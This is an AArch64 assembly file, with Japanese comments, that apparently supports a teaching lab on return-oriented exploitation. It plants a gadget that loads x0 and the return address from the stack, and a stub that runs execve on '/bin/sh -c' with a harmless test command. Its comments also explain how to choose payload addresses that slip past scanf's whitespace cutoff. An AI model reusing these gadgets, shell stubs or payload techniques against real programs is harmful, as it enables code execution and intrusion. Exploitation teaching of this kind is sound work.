/*
 * AArch64 用のガジェット供給。
 * 現実のプログラムなら必ず持っている epilogue 相当を、教材用に明示的に置く。
 *
 *   gadget_set_x0:  ldp x0, x30, [sp], #16 ; ret
 *       [sp]   -> x0（呼びたい関数の第1引数）
 *       [sp+8] -> x30（ret の飛び先 = 次の関数）
 *
 *   gadget_exec_cmd: execve("/bin/sh", {"/bin/sh","-c",cmd,NULL}, NULL)
 *       libc のアドレスを知らなくても、固定アドレスだけでコマンドを実行できる。
 *
 *   binsh / cmd: 文字列。PIE 無効なのでアドレスは固定。
 *
 * 注意: scanf("%s") は空白文字（0x09-0x0d, 0x20）で入力を切る。
 * ペイロードに埋めるアドレスは、そのバイトを含まないものを選ぶ必要がある。
 * （実際 0x40000009bf90 のような libc アドレスは 0x09 を含むため切られた）
 */

.text
.global gadget_set_x0
.type gadget_set_x0, %function
gadget_set_x0:
    ldp x0, x30, [sp], #16
    ret
.size gadget_set_x0, . - gadget_set_x0

.global gadget_exec_cmd
.type gadget_exec_cmd, %function
gadget_exec_cmd:
    adrp x0, binsh
    add  x0, x0, :lo12:binsh
    adrp x1, argv
    add  x1, x1, :lo12:argv
    mov  x2, xzr
    mov  x8, #221          /* __NR_execve */
    svc  #0
.size gadget_exec_cmd, . - gadget_exec_cmd

.data
.global binsh
.type binsh, %object
binsh:
    .asciz "/bin/sh"
.size binsh, . - binsh

.global dashc
dashc:
    .asciz "-c"

.global cmd
.type cmd, %object
cmd:
    .asciz "id; uname -m; echo PWNED_AARCH64"
.size cmd, . - cmd

.global argv
.type argv, %object
argv:
    .quad binsh
    .quad dashc
    .quad cmd
    .quad 0
.size argv, . - argv
